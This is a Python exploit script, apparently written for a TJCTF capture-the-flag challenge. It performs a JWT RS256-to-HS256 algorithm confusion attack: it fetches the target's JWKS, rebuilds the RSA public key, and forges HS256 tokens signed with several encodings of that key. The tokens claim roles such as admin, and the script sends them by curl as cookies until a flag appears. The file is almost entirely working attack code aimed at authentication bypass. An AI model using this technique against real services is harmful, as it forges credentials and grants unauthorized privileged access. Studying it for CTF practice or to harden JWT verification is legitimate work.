#!/usr/bin/env python3
"""RS256 → HS256 algorithm confusion attack.

Server stores RSA public key. If verifier uses key without checking alg,
attacker can craft alg=HS256 token signed with the public key as HMAC secret.
"""
import base64, json, hmac, hashlib, subprocess, sys, urllib.request

URL = sys.argv[1] if len(sys.argv) > 1 else 'https://paper-trail-f50b12dac0fe793c.tjc.tf'

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    if isinstance(d, str): d = d.encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

# Fetch JWKS
jwks = json.loads(urllib.request.urlopen(f'{URL}/.well-known/jwks.json').read())
k = jwks['keys'][0]
print(f'JWKS key: kid={k["kid"]}, n[:40]={k["n"][:40]}...')

# Reconstruct PEM public key from n, e
def jwk_to_pem(n_b64u, e_b64u):
    """Return DER-encoded public key PEM."""
    n = int.from_bytes(base64.urlsafe_b64decode(n_b64u + '=='*(-len(n_b64u)%4)), 'big')
    e = int.from_bytes(base64.urlsafe_b64decode(e_b64u + '=='*(-len(e_b64u)%4)), 'big')
    try:
        from cryptography.hazmat.primitives.asymmetric import rsa
        from cryptography.hazmat.primitives import serialization
        pubkey = rsa.RSAPublicNumbers(e, n).public_key()
        pem = pubkey.public_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PublicFormat.SubjectPublicKeyInfo,
        )
        return pem
    except ImportError:
        # Manual DER encoding (simpler approach)
        raise

pem = jwk_to_pem(k['n'], k['e'])
print(f'Reconstructed PEM:\n{pem.decode()}')

def test_token(token, label):
    r = subprocess.run(['curl', '-sL', f'{URL}/drawer', '-A', 'Mozilla/5.0',
                        '-b', f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=15)
    body = r.stdout
    if 'tjctf{' in body:
        print(f'[{label}] *** FLAG ***\n{body[:2000]}')
        return True
    msg_start = body.find('<p class="denied">')
    if msg_start >= 0:
        msg = body[msg_start:body.find('</p>', msg_start)+4]
    elif 'panel' in body:
        # Maybe success without flag indicator
        msg_start = body.find('<section class="panel">')
        msg = body[msg_start:msg_start+500] if msg_start>=0 else body[:300]
    else:
        msg = body[:300]
    print(f'[{label}] {msg.strip()[:250]}')
    return False

# Try multiple PEM formats as HMAC key
candidates = [
    ('pem_raw', pem),
    ('pem_no_newline_end', pem.rstrip()),
    ('pem_no_newlines', pem.replace(b'\n', b'')),
    ('pem_lf_only', pem),
    ('pem_crlf', pem.replace(b'\n', b'\r\n')),
]
# Try also raw DER (decoded)
import re
b64der = b''.join(re.findall(rb'^[^-].*$', pem, re.MULTILINE))
candidates.append(('der_b64decode', base64.b64decode(b64der.replace(b'\n',b''))))

base_payload = {
    "iss":"paper-trail-office","aud":"paper-trail-visitors",
    "sub":"67181ec5e2442dee","name":"Alex","role":"admin",
    "iat":1779007434,"nbf":1779007434,"exp":1799999999
}

# Try with kid AND without
for kid_setting in [k['kid'], None]:
    header = {'alg':'HS256','typ':'JWT'}
    if kid_setting:
        header['kid'] = kid_setting
    h_b64 = b64url(header)
    for role in ['admin','staff','clerk','auditor','manager','vault','keeper','archivist']:
        p = dict(base_payload); p['role'] = role
        p_b64 = b64url(p)
        msg = f'{h_b64}.{p_b64}'.encode()
        for cname, ckey in candidates:
            sig = hmac.new(ckey, msg, hashlib.sha256).digest()
            sig_b64 = base64.urlsafe_b64encode(sig).rstrip(b'=').decode()
            token = f'{h_b64}.{p_b64}.{sig_b64}'
            kid_lbl = f"kid={kid_setting}" if kid_setting else "no-kid"
            label = f'HS256 {kid_lbl} role={role} key={cname}'
            if test_token(token, label):
                sys.exit(0)
